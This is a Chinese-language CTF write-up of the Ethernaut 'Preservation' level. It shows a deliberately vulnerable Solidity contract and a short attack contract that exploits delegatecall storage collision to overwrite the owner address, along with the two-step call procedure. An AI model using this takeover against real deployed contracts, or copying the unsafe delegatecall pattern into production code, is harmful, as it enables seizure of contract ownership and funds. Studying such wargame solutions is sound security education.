---
title: "Ethernaut 16 · Preservation"
status: "published"
publishedAt: "2023-02-22T12:00:00+08:00"
summary: "从库合约理解委托调用与存储布局之间的关系。"
category: "Ethernaut"
seriesOrder: 16
tags: ["Ethernaut", "合约安全", "委托调用", "存储布局"]
---

![文章封面](./images/photo-dd13f89ab1b3.webp)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {

  // public library contracts
  address public timeZone1Library;
  address public timeZone2Library;
  address public owner;
  uint storedTime;
  // Sets the function signature for delegatecall
  bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

  constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
    timeZone1Library = _timeZone1LibraryAddress;
    timeZone2Library = _timeZone2LibraryAddress;
    owner = msg.sender;
  }

  // set the time for timezone 1
  function setFirstTime(uint _timeStamp) public {
    timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }

  // set the time for timezone 2
  function setSecondTime(uint _timeStamp) public {
    timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
  }
}

// Simple library contract to set the time
contract LibraryContract {

  // stores a timestamp
  uint storedTime;

  function setTime(uint _time) public {
    storedTime = _time;
  }
}
```

在这个合约中，**`delegatecall`** 可能导致调用者的权限泄露。这是因为 **`delegatecall`** 可以将调用者的上下文环境传递给被调用的合约，包括调用者的存储空间和权限等。如果被调用的合约能够利用这些信息，就可能导致调用者的权限泄露。

在这个合约中，**`delegatecall`** 调用的目标合约是 **`LibraryContract`**，并且它的 **`setTime`** 函数是公共函数，可以被任何人调用。如果有人恶意地修改了 **`LibraryContract`** 的实现代码，就可能导致安全问题，因为攻击者可以利用 **`delegatecall`** 将恶意代码的上下文环境传递给 **`LibraryContract`**，并在其中执行恶意操作，例如修改调用者的存储空间或转移调用者的资金等。

直接来看攻击合约

```solidity
contract Hack{
    address public timeZone1Library;
  address public timeZone2Library;
  address public owner;

  function setTime(uint _time ) public{
      owner = address(0x0c04d5915640D23FDC5f8ecaCC3197d8b94f5474);
  }
}
```

因为原题调用的是代理合约中的setTime函数，但是代理函数中可以将上下文环境上传给合约，所以我们在代理函数中书写攻击合约，直接将owner更改为我们的地址，攻击过程如下：

第一步，我们先将部署好的攻击合约地址用setFirstTime传输给原合约，这样下一次调用的代理合约就是我们的攻击合约

第二部，再次调用setFirstTime函数，来调用我们攻击合约中的setTime（）函数，（注意，这一步要将gas调高），可以看到原合约的owner已经改为了我们的钱包地址

![Ethernaut 16 · Preservation · 图 1](./images/figure-01.png)

![Ethernaut 16 · Preservation · 图 2](./images/figure-02.png)
